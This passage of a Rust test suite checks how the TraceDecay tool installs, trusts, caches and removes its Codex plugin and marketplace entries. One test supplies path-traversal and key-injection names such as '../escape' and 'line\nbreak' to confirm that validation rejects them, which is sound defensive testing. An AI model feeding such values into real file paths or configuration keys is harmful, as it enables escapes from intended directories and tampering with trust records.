    let seed = codex_embedded_plugin_files()
        .into_iter()
        .find_map(|(relative, contents)| (relative == "hooks/hooks.json").then_some(contents))
        .unwrap();
    std::fs::write(
        hooks_dir.join("hooks.json"),
        codex_plugin_hooks(seed, TEST_BIN).unwrap(),
    )
    .unwrap();

    let followup = codex_hook_trust_followup(home.path())
        .expect("untrusted hooks must keep the /hooks follow-up in place");
    assert!(
        followup.contains("/hooks"),
        "guidance must name the Codex-owned trust step: {followup}"
    );

    // Record explicit, current trust exactly as Codex's own `/hooks` flow
    // writes it: an explicit [hooks.state] table plus one record per hook.
    let config_path = codex_config_path(home.path());
    std::fs::create_dir_all(config_path.parent().unwrap()).unwrap();
    let mut config = String::from("[hooks.state]\n");
    for entry in managed_entries(TEST_BIN) {
        config.push_str(&format!(
            "[hooks.state.\"{}\"]\ntrusted_hash = \"{}\"\n",
            entry.trust_key, entry.hash
        ));
    }
    std::fs::write(&config_path, config).unwrap();

    assert_eq!(
        codex_hook_trust_followup(home.path()),
        None,
        "explicit current trust for every managed hook ends the follow-up"
    );
}

#[test]
fn codex_marketplace_identity_rejects_path_and_trust_key_injection() {
    let home = tempfile::tempdir().expect("tempdir");
    let marketplace_path = codex_personal_marketplace_path(home.path());
    std::fs::create_dir_all(marketplace_path.parent().unwrap()).unwrap();

    for unsafe_name in [
        "../escape",
        "/absolute",
        r"parent\child",
        "name:hooks",
        "line\nbreak",
    ] {
        std::fs::write(
            &marketplace_path,
            serde_json::json!({"name": unsafe_name, "plugins": []}).to_string(),
        )
        .unwrap();
        let err = codex_personal_marketplace_name(home.path()).unwrap_err();
        assert!(
            err.to_string().contains("safe ASCII path segment"),
            "unsafe marketplace name {unsafe_name:?} produced {err}"
        );
        assert_eq!(
            codex_cached_marketplace_name(home.path()),
            CODEX_DEFAULT_MARKETPLACE_NAME,
            "an unsafe marketplace identity must not influence cache paths"
        );
    }
}

fn install_ctx(home: &Path) -> InstallContext {
    InstallContext {
        profile: tracedecay_runtime_core::config::ProfileRoot::under_home(home),
        home: home.to_path_buf(),
        tracedecay_bin: TEST_BIN.to_string(),
        project_root: None,
        serve_args: Default::default(),
    }
}

/// The personal plugin source plus its marketplace entry, as a completed
/// Core install leaves them.
fn install_codex_personal_bootstrap(home: &Path, tracedecay_bin: &str) -> Result<PathBuf> {
    let install_dir = codex_plugin_install_dir(home);
    let profile = ProfileRoot::under_home(home);
    install_codex_plugin_bundle(
        &install_dir,
        tracedecay_bin,
        &ServeArgs::default(),
        InstallScope::Global,
        profile.data_dir(),
    )?;
    install_codex_marketplace_entry(
        &codex_personal_marketplace_path(home),
        "personal",
        "Personal",
        CODEX_GLOBAL_PLUGIN_SOURCE_PATH,
    )?;
    Ok(install_dir)
}

fn copy_rendered_bundle_to_native_cache(
    home: &Path,
    tracedecay_bin: &str,
) -> Vec<(&'static str, String)> {
    let rendered = rendered_global_plugin_files(tracedecay_bin, &ServeArgs::default()).unwrap();
    super::super::native_cache_fixture::materialize_cached_bundle(
        &codex_plugin_install_dir(home),
        &codex_plugin_current_cached_install_dir(home),
        rendered.iter().map(|(relative, _)| *relative),
    );
    rendered
}

fn write_exact_native_activation(home: &Path, tracedecay_bin: &str) {
    install_codex_personal_bootstrap(home, tracedecay_bin).unwrap();
    let config = codex_config_path(home);
    std::fs::create_dir_all(config.parent().unwrap()).unwrap();
    std::fs::write(
        &config,
        "[plugins.\"tracedecay@personal\"]\nenabled = true\n",
    )
    .unwrap();
    copy_rendered_bundle_to_native_cache(home, tracedecay_bin);
}

// Only evaluated when an activation assertion fails: identify the failing
// production stage and bounded byte differences without printing bundle contents.
fn native_activation_diagnostics(
    profile: &ProfileRoot,
    home: &Path,
    tracedecay_bin: &str,
) -> String {
    const MAX_DETAILS: usize = 8;
    let serve_args = ServeArgs::default();
    let mut details = vec![format!(
        "marketplace={:?}; manifest={:?}; enabled={:?}; cache_matches={:?}",
        codex_exact_personal_marketplace_name(home),
        codex_source_manifest_matches_catalog_version(home),
        codex_plugin_enabled(home),
        codex_loaded_cache_matches_rendered_bundle(
            profile,
            home,
            Some((tracedecay_bin, &serve_args))
        ),
    )];
    let rendered = match rendered_global_plugin_files(tracedecay_bin, &serve_args) {
        Ok(rendered) => rendered,
        Err(error) => return format!("{}; render error={error}", details.join("\n")),
    };
    let source = codex_plugin_install_dir(home);
    let cache = codex_plugin_current_cached_install_dir(home);
    let fingerprint = |bytes: &[u8]| {
        format!(
            "len={} sha256={}",
            bytes.len(),
            hex::encode(Sha256::digest(bytes))
        )
    };
    let mut differences = Vec::new();
    let mut difference_count = 0;
    for (relative, expected) in &rendered {
        for (label, root) in [("source", &source), ("cache", &cache)] {
            let observed = std::fs::read(root.join(relative));
            if observed
                .as_ref()
                .is_ok_and(|bytes| bytes.as_slice() == expected.as_bytes())
            {
                continue;
            }
            difference_count += 1;
            if differences.len() < MAX_DETAILS {
                let observed = match observed {
                    Ok(bytes) => fingerprint(&bytes),
                    Err(error) => format!("error={:?}", error.kind()),
                };
                differences.push(format!(
                    "{label}/{relative}: actual({observed}), expected({})",
                    fingerprint(expected.as_bytes()),
                ));
            }
        }
    }
    details.push(format!(
        "differing_files={difference_count}; first {MAX_DETAILS}={differences:?}"
    ));
    let relatives = rendered
        .iter()
        .map(|(relative, _)| (*relative).to_string())
        .collect();
    match codex_expected_discovery_relatives(profile.data_dir(), home, relatives) {
        Ok(expected) => {
            details.push(format!(
                "discovery_matches={:?}",
                observed_bundle_discovery_matches(
                    &source,
                    &cache,
                    &expected,
                    CODEX_DISCOVERY_ROOTS
                ),
            ));
            for (label, root) in [("source", &source), ("cache", &cache)] {
                match unexpected_bundle_entrypoints(root, &expected, CODEX_DISCOVERY_ROOTS) {
                    Ok(paths) => details.push(format!(
                        "{label} unexpected_entrypoints={}; first {MAX_DETAILS}={:?}",
                        paths.len(),
                        &paths[..paths.len().min(MAX_DETAILS)],
                    )),
                    Err(error) => details.push(format!("{label} discovery error={error}")),
                }
            }
        }
        Err(()) => details.push("expected discovery error".to_string()),
    }
    details.join("\n")
}

#[test]
fn native_activation_binds_enabled_key_to_exact_marketplace_and_cache() {
    let home = tempfile::tempdir().unwrap();
    let profile = &tracedecay_runtime_core::config::ProfileRoot::under_home(home.path());
    write_exact_native_activation(home.path(), TEST_BIN);
    assert_eq!(
        codex_plugin_install_dir(home.path()),
        home.path().join(".codex/plugins/tracedecay")
    );
    assert!(!home.path().join("plugins/tracedecay").exists());
    let marketplace: serde_json::Value = serde_json::from_slice(
        &std::fs::read(codex_personal_marketplace_path(home.path())).unwrap(),
    )
    .unwrap();
    assert_eq!(
        marketplace
            .pointer("/plugins/0/source/path")
            .and_then(serde_json::Value::as_str),
        Some("./.codex/plugins/tracedecay")
    );
    assert!(
        codex_plugin_activation_state(
            profile,
            home.path(),
            Some((TEST_BIN, &ServeArgs::default()))
        )
        .unwrap()
    );

    std::fs::write(
        codex_config_path(home.path()),
        "[plugins.\"tracedecay@other\"]\nenabled = true\n",
    )
    .unwrap();
    assert!(
        !codex_plugin_activation_state(
            profile,
            home.path(),
            Some((TEST_BIN, &ServeArgs::default()))
        )
        .unwrap()
    );
}

#[test]
fn native_activation_rejects_cache_from_another_marketplace() {
    let home = tempfile::tempdir().unwrap();
    let profile = &tracedecay_runtime_core::config::ProfileRoot::under_home(home.path());
    write_exact_native_activation(home.path(), TEST_BIN);
    let exact = codex_plugin_current_cached_install_dir(home.path());
    let other = codex_plugin_cached_root(home.path(), "other").join(crate::PRODUCT_VERSION);
    std::fs::create_dir_all(other.parent().unwrap()).unwrap();
    std::fs::rename(exact, other).unwrap();

    assert!(
        !codex_plugin_activation_state(
            profile,
            home.path(),
            Some((TEST_BIN, &ServeArgs::default()))
        )
        .unwrap()
    );
}

#[test]
fn native_activation_rejects_marketplace_source_path_drift() {
    let home = tempfile::tempdir().unwrap();
    let profile = &tracedecay_runtime_core::config::ProfileRoot::under_home(home.path());
    write_exact_native_activation(home.path(), TEST_BIN);
    let marketplace_path = codex_personal_marketplace_path(home.path());
    let mut marketplace: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&marketplace_path).unwrap()).unwrap();
    marketplace["plugins"][0]["source"]["path"] = json!("./plugins/other");
    std::fs::write(
        marketplace_path,
        serde_json::to_vec_pretty(&marketplace).unwrap(),
    )
    .unwrap();

    assert!(
        !codex_plugin_activation_state(
            profile,
            home.path(),
            Some((TEST_BIN, &ServeArgs::default()))
        )
        .unwrap()
    );
}

#[test]
fn native_cache_content_drift_and_binary_relocation_require_refresh() {
    let home = tempfile::tempdir().unwrap();
    let profile = &tracedecay_runtime_core::config::ProfileRoot::under_home(home.path());
    let old_bin = "/old/bin/tracedecay";
    let new_bin = "/relocated/bin/tracedecay";
    write_exact_native_activation(home.path(), old_bin);
    assert!(
        codex_plugin_is_natively_active(
            profile,
            home.path(),
            Some((old_bin, &ServeArgs::default()))
        )
        .unwrap(),
        "initial native activation: {}",
        native_activation_diagnostics(profile, home.path(), old_bin),
    );

    let retired_skill =
        codex_plugin_current_cached_install_dir(home.path()).join("skills/retired/SKILL.md");
    std::fs::create_dir_all(retired_skill.parent().unwrap()).unwrap();
    std::fs::write(&retired_skill, "# stale auto-discovered skill\n").unwrap();
    assert!(
        !codex_plugin_is_natively_active(
            profile,
            home.path(),
            Some((old_bin, &ServeArgs::default()))
        )
        .unwrap(),
        "retired cache entry must deactivate: {}",
        native_activation_diagnostics(profile, home.path(), old_bin),
    );
    std::fs::remove_file(retired_skill).unwrap();
    assert!(
        codex_plugin_is_natively_active(
            profile,
            home.path(),
            Some((old_bin, &ServeArgs::default()))
        )
        .unwrap(),
        "removing retired entry must reactivate: {}",
        native_activation_diagnostics(profile, home.path(), old_bin),
    );

    std::fs::write(
        codex_plugin_current_cached_install_dir(home.path()).join(".mcp.json"),
        "{}\n",
    )
    .unwrap();
    assert!(
        !codex_plugin_is_natively_active(
            profile,
            home.path(),
            Some((old_bin, &ServeArgs::default()))
        )
        .unwrap(),
        "cache byte drift must deactivate: {}",
        native_activation_diagnostics(profile, home.path(), old_bin),
    );
    copy_rendered_bundle_to_native_cache(home.path(), old_bin);
    assert!(
        codex_plugin_is_natively_active(
            profile,
            home.path(),
            Some((old_bin, &ServeArgs::default()))
        )
        .unwrap(),
        "refreshing original bundle must reactivate: {}",
        native_activation_diagnostics(profile, home.path(), old_bin),
    );

    install_codex_personal_bootstrap(home.path(), new_bin).unwrap();
    assert!(
        !codex_plugin_is_natively_active(
            profile,
            home.path(),
            Some((new_bin, &ServeArgs::default()))
        )
        .unwrap(),
        "binary relocation must require refresh: {}",
        native_activation_diagnostics(profile, home.path(), new_bin),
    );
    let rendered = copy_rendered_bundle_to_native_cache(home.path(), new_bin);
    super::super::native_cache_fixture::assert_rendered_bundle_bytes(
        &codex_plugin_install_dir(home.path()),
        &codex_plugin_current_cached_install_dir(home.path()),
        &rendered,
    );
    assert!(
        codex_plugin_is_natively_active(
            profile,
            home.path(),
            Some((new_bin, &ServeArgs::default()))
        )
        .unwrap(),
        "refreshing relocated bundle must reactivate: {}",
        native_activation_diagnostics(profile, home.path(), new_bin),
    );
}

#[test]
fn native_cache_same_size_unchanged_mtime_content_drift_deactivates() {
    let home = tempfile::tempdir().unwrap();
    let profile = &tracedecay_runtime_core::config::ProfileRoot::under_home(home.path());
    write_exact_native_activation(home.path(), TEST_BIN);
    assert!(
        codex_plugin_is_natively_active(
            profile,
            home.path(),
            Some((TEST_BIN, &ServeArgs::default()))
        )
        .unwrap(),
        "initial native activation: {}",
        native_activation_diagnostics(profile, home.path(), TEST_BIN),
    );

    let rendered = rendered_global_plugin_files(TEST_BIN, &ServeArgs::default()).unwrap();
    let relative = rendered
        .iter()
        .find(|(relative, _)| relative.starts_with("skills/"))
        .map(|(relative, _)| *relative)
        .expect("the Codex bundle ships at least one skill file");
    let cached = codex_plugin_current_cached_install_dir(home.path()).join(relative);
    let original = std::fs::read(&cached).unwrap();
    let modified = std::fs::metadata(&cached).unwrap().modified().unwrap();
    let mut drifted = original.clone();
    let letter = drifted
        .iter()
        .rposition(u8::is_ascii_alphabetic)
        .expect("a rendered skill file contains letters");
    drifted[letter] = if drifted[letter] == b'a' { b'b' } else { b'a' };
    assert_eq!(
        drifted.len(),
        original.len(),
        "the drift must keep {relative} the same size"
    );
    assert_ne!(drifted, original);

    std::fs::write(&cached, &drifted).unwrap();
    std::fs::OpenOptions::new()
        .write(true)
        .open(&cached)
        .unwrap()
        .set_modified(modified)
        .unwrap();
    assert_eq!(
        std::fs::metadata(&cached).unwrap().modified().unwrap(),
        modified,
        "the drift must keep {relative}'s mtime"
    );

    assert!(
        !codex_plugin_is_natively_active(
            profile,
            home.path(),
            Some((TEST_BIN, &ServeArgs::default()))
        )
        .unwrap(),
        "a same-size byte change with an unchanged mtime must deactivate: {}",
        native_activation_diagnostics(profile, home.path(), TEST_BIN),
    );
}

#[test]
fn redeploy_preserves_foreign_discovery_and_support_bytes() {
    let home = tempfile::tempdir().unwrap();
    let profile = &tracedecay_runtime_core::config::ProfileRoot::under_home(home.path());
    write_exact_native_activation(home.path(), TEST_BIN);
    let source = codex_plugin_install_dir(home.path());
    let operator_skill = source.join("skills/operator-owned/SKILL.md");
    std::fs::create_dir_all(operator_skill.parent().unwrap()).unwrap();
    let operator_skill_bytes = b"---\nname: operator-owned\ndescription: Use the TraceDecay MCP safely\n---\n\nCall `tracedecay_context` for indexed code.\n";
    std::fs::write(&operator_skill, operator_skill_bytes).unwrap();
    let support_root = source.join("skills/operator-owned");
    let operator_support = support_root.join("operator-notes.txt");
    let operator_support_bytes = b"preserve operator TraceDecay MCP support bytes";
    std::fs::write(&operator_support, operator_support_bytes).unwrap();
    let reference = support_root.join("reference.md");
    let reference_bytes = b"Operator reference for tracedecay_message_search";
    std::fs::write(&reference, reference_bytes).unwrap();
    let helper = source.join("hooks/helper.py");
    let helper_bytes = b"# operator helper for tracedecay_lcm_describe\n";
    std::fs::write(&helper, helper_bytes).unwrap();
    assert!(
        !codex_plugin_is_natively_active(
            profile,
            home.path(),
            Some((TEST_BIN, &ServeArgs::default()))
        )
        .unwrap()
    );

    install_codex_personal_bootstrap(home.path(), TEST_BIN).unwrap();
    assert_eq!(
        std::fs::read(&operator_skill).unwrap(),
        operator_skill_bytes
    );
    assert_eq!(
        std::fs::read(&operator_support).unwrap(),
        operator_support_bytes
    );
    assert_eq!(std::fs::read(&reference).unwrap(), reference_bytes);
    assert_eq!(std::fs::read(&helper).unwrap(), helper_bytes);
    assert!(
        !codex_plugin_is_natively_active(
            profile,
            home.path(),
            Some((TEST_BIN, &ServeArgs::default()))
        )
        .unwrap()
    );
}

#[test]
fn install_preview_refuses_foreign_entrypoints_as_ownership_conflict() {
    use crate::agents::host_bundle::{
        HostBundleError, HostBundleLifecycleOpV1, HostBundleWriterV1,
        HostComponentSetExecutionRequestV1, HostComponentSetLifecycleRequestV1,
        HostComponentSetTransactionV1, HostKindV1,
    };

    let home = tempfile::tempdir().unwrap();
    let lifecycle = tempfile::tempdir().unwrap();
    let source = install_codex_personal_bootstrap(home.path(), TEST_BIN).unwrap();
    let operator_skill = source.join("skills/operator-owned/SKILL.md");
    std::fs::create_dir_all(operator_skill.parent().unwrap()).unwrap();
    std::fs::write(&operator_skill, "---\nname: operator-owned\n---\n").unwrap();
    assert_eq!(
        CodexIntegration
            .foreign_bundle_entrypoints(
                &[HostComponentV1::ContextMcp],
                home.path(),
                &home.path().join(".tracedecay"),
            )
            .unwrap(),
        Vec::<PathBuf>::new(),
        "an MCP-only set never loads the plugin source"
    );

    let component_set =
        crate::agents::host_bundle_registry::verified_embedded_host_component_set_with_tracedecay_bin(
            HostKindV1::Codex,
            &[HostComponentV1::Core],
            0,
            TEST_BIN,
            &crate::agents::serve_args::ServeArgs::default(),
        )
        .unwrap();
    let request = HostComponentSetExecutionRequestV1 {
        lifecycle: HostComponentSetLifecycleRequestV1 {
            operation: HostBundleLifecycleOpV1::Install,
            expected_host: HostKindV1::Codex,
            expected_components: vec![HostComponentV1::Core],
            explicit_confirmation: true,
            explicit_adoption: false,
        },
        operation_id: [41; 16],
    };
    let mut writer =
        HostBundleWriterV1::open_with_lifecycle_root(home.path(), lifecycle.path()).unwrap();
    let mut registration = crate::agents::host_component_registration::CatalogHostComponentRegistrationAuthority::new_with_tracedecay_bin(
        &tracedecay_runtime_core::config::ProfileRoot::under_home(home.path()),
        "codex",
        home.path(),
        request.lifecycle.operation,
        TEST_BIN.to_string(),
    )
    .unwrap();
    let error = HostComponentSetTransactionV1::new(&mut writer)
        .preview(
            &component_set.component_set,
            &request,
            &component_set,
            &mut registration,
        )
        .expect_err("a foreign entrypoint in the plugin source must refuse install");

    let HostBundleError::OwnershipConflict(message) = error else {
        panic!("expected an ownership conflict, got {error:?}");
    };
    assert!(
        message.contains(&operator_skill.display().to_string()),
        "{message}"
    );
    assert!(operator_skill.is_file(), "preview mutates nothing");
}

const RETIRED_SKILL: &str = ".codex/plugins/tracedecay/skills/managing-work/SKILL.md";
const RETIRED_SKILL_BYTES: &[u8] = b"---\nname: managing-work\ndescription: retired\n---\n";

/// A home whose Codex plugin source still carries a skill an earlier release
/// shipped and recorded in its Core install receipt, beside every current
/// bundle file that release would also have recorded.
fn home_with_receipt_owned_retired_skill(
    component_set: &crate::agents::host_bundle_registry::VerifiedEmbeddedHostComponentSetV1,
) -> (tempfile::TempDir, ProfileRoot, PathBuf) {
    use crate::agents::host_bundle::{HostKindV1, resolved_host_bundle_lifecycle_root};

    let home = tempfile::tempdir().unwrap();
    let profile = ProfileRoot::under_home(home.path());
    let lifecycle = resolved_host_bundle_lifecycle_root(profile.data_dir());
    fs::create_dir_all(&lifecycle).unwrap();
    install_codex_personal_bootstrap(home.path(), TEST_BIN).unwrap();
    let retired = home.path().join(RETIRED_SKILL);
    fs::create_dir_all(retired.parent().unwrap()).unwrap();
    fs::write(&retired, RETIRED_SKILL_BYTES).unwrap();
    let mut recorded = vec![(RETIRED_SKILL.to_owned(), RETIRED_SKILL_BYTES.to_vec())];
    for artifact in &component_set.component_set.components[0].manifest.artifacts {
        if let Ok(bytes) = fs::read(home.path().join(&artifact.relative_path)) {
            recorded.push((artifact.relative_path.clone(), bytes));
        }
    }
    let recorded = recorded
        .iter()
        .map(|(relative, bytes)| (relative.as_str(), bytes.as_slice()))
        .collect::<Vec<_>>();
    crate::agents::host_bundle::write_install_receipt_for_test(
        &lifecycle,
        HostKindV1::Codex,
        HostComponentV1::Core,
        &recorded,
    );
    (home, profile, retired)
}

fn codex_core_request(
    operation: crate::agents::host_bundle::HostBundleLifecycleOpV1,
) -> crate::agents::host_bundle::HostComponentSetExecutionRequestV1 {
    use crate::agents::host_bundle::{
        HostComponentSetExecutionRequestV1, HostComponentSetLifecycleRequestV1, HostKindV1,
    };

    HostComponentSetExecutionRequestV1 {
        lifecycle: HostComponentSetLifecycleRequestV1 {
            operation,
            expected_host: HostKindV1::Codex,
            expected_components: vec![HostComponentV1::Core],
            explicit_confirmation: true,
            explicit_adoption: false,
        },
        operation_id: [43; 16],
    }
}

/// A skill an earlier release shipped is TraceDecay's own receipt-owned
/// orphan, not a foreign file: update plans its receipt-derived removal,
/// install refuses with the update remediation, and a file no receipt records
/// still refuses as foreign.
#[test]
fn update_retires_receipt_owned_skills_and_still_refuses_foreign_entrypoints() {
    use crate::agents::host_bundle::{
        HostArtifactActionV1, HostBundleError, HostBundleLifecycleOpV1, HostBundleWriterV1,
        HostComponentSetRegistrationV1, HostComponentSetTransactionV1, HostKindV1,
        resolved_host_bundle_lifecycle_root,
    };

    let component_set =
        crate::agents::host_bundle_registry::verified_embedded_host_component_set_with_tracedecay_bin(
            HostKindV1::Codex,
            &[HostComponentV1::Core],
            0,
            TEST_BIN,
            crate::agents::TEST_GENERATOR_COMMIT,
            &crate::agents::serve_args::ServeArgs::default(),
        )
        .unwrap();
    let (home, profile, retired) = home_with_receipt_owned_retired_skill(&component_set);
    let registration = |operation| {
        crate::agents::host_component_registration::CatalogHostComponentRegistrationAuthority::new_with_tracedecay_bin(
            &profile,
            "codex",
            home.path(),
            operation,
            TEST_BIN.to_string(),
        )
        .unwrap()
    };

    let install = codex_core_request(HostBundleLifecycleOpV1::Install);
    let error = registration(HostBundleLifecycleOpV1::Install)
        .preflight(&component_set.component_set, &install)
        .expect_err("install never removes orphans, so it must not converge over one");
    let HostBundleError::OwnershipConflict(message) = error else {
        panic!("expected an ownership conflict, got {error:?}");
    };
    assert!(
        message.contains(&retired.display().to_string()),
        "{message}"
    );
    assert!(message.contains("earlier TraceDecay release"), "{message}");
    assert!(message.contains("tracedecay update-plugin"), "{message}");
    assert!(!message.contains("not shipped by any"), "{message}");

    let update = codex_core_request(HostBundleLifecycleOpV1::Update);
    let mut writer = HostBundleWriterV1::open_with_lifecycle_root(
        home.path(),
        resolved_host_bundle_lifecycle_root(profile.data_dir()),
    )
    .unwrap();
    let preview = HostComponentSetTransactionV1::new(&mut writer)
        .preview(
            &component_set.component_set,
            &update,
            &component_set,
            &mut registration(HostBundleLifecycleOpV1::Update),
        )
        .expect("update plans the retired skill's receipt-derived removal");
    assert!(
        preview.component_plans.iter().any(|plan| {
            plan.mutations.iter().any(|mutation| {
                mutation.relative_path == RETIRED_SKILL
                    && mutation.action == HostArtifactActionV1::Remove
            })
        }),
        "{:?}",
        preview.component_plans
    );
    assert_eq!(
        fs::read(&retired).unwrap(),
        RETIRED_SKILL_BYTES,
        "preview mutates nothing"
    );

    fs::write(&retired, "edited by operator").unwrap();
    let changed = HostComponentSetTransactionV1::new(&mut writer).preview(
        &component_set.component_set,
        &update,
        &component_set,
        &mut registration(HostBundleLifecycleOpV1::Update),
    );
    assert!(matches!(
        changed,
        Err(HostBundleError::OwnershipConflict(_))
    ));
    assert_eq!(fs::read(&retired).unwrap(), b"edited by operator");
    fs::write(&retired, RETIRED_SKILL_BYTES).unwrap();

    let operator_skill = home
        .path()
        .join(".codex/plugins/tracedecay/skills/operator-owned/SKILL.md");
    fs::create_dir_all(operator_skill.parent().unwrap()).unwrap();
    fs::write(&operator_skill, "---\nname: operator-owned\n---\n").unwrap();
    let error = registration(HostBundleLifecycleOpV1::Update)
        .preflight(&component_set.component_set, &update)
        .expect_err("a file no receipt records stays foreign");
    let HostBundleError::OwnershipConflict(message) = error else {
        panic!("expected an ownership conflict, got {error:?}");
    };
    assert!(
        message.contains(&operator_skill.display().to_string()),
        "{message}"
    );
    assert!(message.contains("not shipped by any"), "{message}");
    assert!(
        !message.contains(&retired.display().to_string()),
        "{message}"
    );
}

#[test]
fn doctor_separates_receipt_owned_retired_skills_from_foreign_entrypoints() {
    use crate::agents::host_bundle::HostKindV1;

    let component_set =
        crate::agents::host_bundle_registry::verified_embedded_host_component_set_with_tracedecay_bin(
            HostKindV1::Codex,
            &[HostComponentV1::Core],
            0,
            TEST_BIN,
            crate::agents::TEST_GENERATOR_COMMIT,
            &crate::agents::serve_args::ServeArgs::default(),
        )
        .unwrap();
    let (home, profile, retired) = home_with_receipt_owned_retired_skill(&component_set);
    let retired_display = retired.display().to_string();
    let report = || {
        let mut dc = DoctorCounters::quiet();
        doctor_check_plugin(&mut dc, profile.data_dir(), home.path());
        dc
    };

    let only_retired = report();
    assert!(only_retired.checks.iter().any(|check| {
        check.level == crate::agents::DoctorCheckLevelV1::Warning
            && check.message.contains(&retired_display)
            && check.message.contains("tracedecay update-plugin")
    }));
    assert!(!only_retired.checks.iter().any(|check| {
        check.level == crate::agents::DoctorCheckLevelV1::Issue
            && check.message.contains(&retired_display)
    }));

    let operator_skill = home
        .path()
        .join(".codex/plugins/tracedecay/skills/operator-owned/SKILL.md");
    fs::create_dir_all(operator_skill.parent().unwrap()).unwrap();
    fs::write(&operator_skill, "---\nname: operator-owned\n---\n").unwrap();
    let with_foreign = report();
    assert!(with_foreign.checks.iter().any(|check| {
        check.level == crate::agents::DoctorCheckLevelV1::Issue
            && check
                .message
                .contains(&operator_skill.display().to_string())
            && !check.message.contains(&retired_display)
    }));
    assert!(with_foreign.checks.iter().any(|check| {
        check.level == crate::agents::DoctorCheckLevelV1::Warning
            && check.message.contains(&retired_display)
    }));
}

/// Install an executable `codex` on the host-program search path only.
///
/// CI runners carry no `codex` binary while a developer box usually does;
/// pin it here instead of reading whichever the machine has. Only host
/// program resolution sees this directory, the process `PATH` is untouched.
fn install_fake_codex_cli(
    dir: &Path,
) -> tracedecay_runtime_core::config::HostProgramSearchPathGuard {
    // Windows runs neither a shebang script nor one named `.exe`; a batch
    // file is the native spelling the host-program lookup admits.
    #[cfg(windows)]
    std::fs::write(dir.join("codex.cmd"), "@exit /b 0\r\n").unwrap();
    #[cfg(unix)]
    {
        let binary = dir.join("codex");
        write_executable_script(&binary, "#!/bin/sh\nexit 0\n").unwrap();
    }
    tracedecay_runtime_core::config::HostProgramSearchPathGuard::set(dir)
}

/// `codex plugin add tracedecay@personal` resolves the plugin through the
/// personal marketplace, so activation writes that entry itself, inside the
/// transaction's registration boundary, before driving the host CLI.
#[test]
fn activation_registers_the_personal_marketplace_before_plugin_add() {
    let home = tempfile::tempdir().unwrap();
    let cli_dir = tempfile::tempdir().unwrap();
    let _codex_cli = install_fake_codex_cli(cli_dir.path());
    let marketplace_path = codex_personal_marketplace_path(home.path());
    assert!(!marketplace_path.exists());

    CodexIntegration
        .activate_deployed_host_registration(&install_ctx(home.path()))
        .unwrap();

    let marketplace: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&marketplace_path).unwrap()).unwrap();
    assert_eq!(marketplace["name"], "personal");
    assert_eq!(
        marketplace
            .pointer("/plugins/0/source/path")
            .and_then(serde_json::Value::as_str),
        Some(CODEX_GLOBAL_PLUGIN_SOURCE_PATH)
    );
}

/// Activation must record hook trust even when Codex already reports the
/// plugin natively active (no `codex plugin add` run): an already-current
/// install can still carry missing or stale trust, and the canonical
/// install/update/repair transaction reaches this method for both cases.
#[test]
fn activation_records_hook_trust_for_already_active_install() {
    let home = tempfile::tempdir().unwrap();
    write_exact_native_activation(home.path(), TEST_BIN);
    let config_path = codex_config_path(home.path());
    std::fs::write(
        &config_path,
        "model = \"gpt-5\"\n\n[plugins.\"tracedecay@personal\"]\nenabled = true\n",
    )
    .unwrap();

    CodexIntegration
        .activate_deployed_host_registration(&install_ctx(home.path()))
        .unwrap();

    let updated = load_toml_file(&config_path).unwrap();
    assert_eq!(updated["model"].as_str().unwrap(), "gpt-5");
    assert_eq!(
        updated["plugins"]["tracedecay@personal"]["enabled"].as_bool(),
        Some(true)
    );
    let entries = managed_entries(TEST_BIN);
    assert_eq!(
        codex_plugin_hook_trust_state(&updated, &entries),
        CodexHookTrustState::Trusted
    );
    assert_eq!(codex_hook_trust_followup(home.path()), None);
}

/// Uninstall must not leave the managed trust records behind: they count as
/// registration residue and would hold the post-uninstall registration state
/// at Repairable instead of Missing. Foreign plugins' records and unrelated
/// user config stay untouched.
#[test]
fn deactivation_prunes_managed_hook_trust_and_preserves_foreign_records() {
    let home = tempfile::tempdir().unwrap();
    install_codex_personal_bootstrap(home.path(), TEST_BIN).unwrap();
    let config_path = codex_config_path(home.path());
    std::fs::create_dir_all(config_path.parent().unwrap()).unwrap();
    std::fs::write(
        &config_path,
        r#"model = "gpt-5"

[hooks.state."other@plugin:hooks/hooks.json:session_start:0:0"]
trusted_hash = "sha256:foreign"
"#,
    )
    .unwrap();
    sync_codex_hook_trust(home.path(), TEST_BIN).unwrap();
    let seeded = load_toml_file(&config_path).unwrap();
    assert_eq!(
        seeded["hooks"]["state"].as_table().unwrap().len(),
        CODEX_MANAGED_HOOKS.len() + 1
    );

    // No activation record and no current cache: deactivation takes the
    // no-CLI branch and must still prune the managed trust records.
    CodexIntegration
        .deactivate_deployed_host_registration(&install_ctx(home.path()))
        .unwrap();

    let pruned = load_toml_file(&config_path).unwrap();
    assert_eq!(pruned["model"].as_str().unwrap(), "gpt-5");
    let state = pruned["hooks"]["state"].as_table().unwrap();
    assert_eq!(
        state.keys().collect::<Vec<_>>(),
        vec!["other@plugin:hooks/hooks.json:session_start:0:0"],
        "only the foreign record survives deactivation"
    );
    assert!(
        std::fs::read_to_string(&config_path)
            .unwrap()
            .lines()
            .any(|line| line == "[hooks.state]"),
        "surviving foreign records keep the explicit [hooks.state] table"
    );

    // With no foreign records the emptied hooks tables disappear entirely and
    // the hook-trust residue is gone.
    std::fs::write(&config_path, "model = \"gpt-5\"\n").unwrap();
    install_codex_personal_bootstrap(home.path(), TEST_BIN).unwrap();
    sync_codex_hook_trust(home.path(), TEST_BIN).unwrap();
    CodexIntegration
        .deactivate_deployed_host_registration(&install_ctx(home.path()))
        .unwrap();
    assert_eq!(
        std::fs::read_to_string(&config_path).unwrap(),
        "model = \"gpt-5\"\n",
        "an emptied [hooks] tree is dropped rather than left hollow"
    );

    // Idempotent: pruning with nothing to prune leaves the file byte-stable.
    let before = std::fs::read(&config_path).unwrap();
    CodexIntegration
        .deactivate_deployed_host_registration(&install_ctx(home.path()))
        .unwrap();
    assert_eq!(std::fs::read(&config_path).unwrap(), before);
}

#[test]
fn deactivation_fails_on_corrupt_plugins_table() {
    let home = tempfile::tempdir().unwrap();
    install_codex_marketplace_entry(
        &codex_personal_marketplace_path(home.path()),
        "personal",
        "Personal",
        CODEX_GLOBAL_PLUGIN_SOURCE_PATH,
    )
    .unwrap();
    let config_path = codex_config_path(home.path());
    std::fs::create_dir_all(config_path.parent().unwrap()).unwrap();
    std::fs::write(&config_path, "plugins = \"corrupt\"\n").unwrap();

    let error = CodexIntegration
        .deactivate_deployed_host_registration(&install_ctx(home.path()))
        .expect_err("a corrupt plugins table must fail deactivate");
    assert!(
        error
            .to_string()
            .contains("could not read Codex native plugin activation state"),
        "{error}"
    );
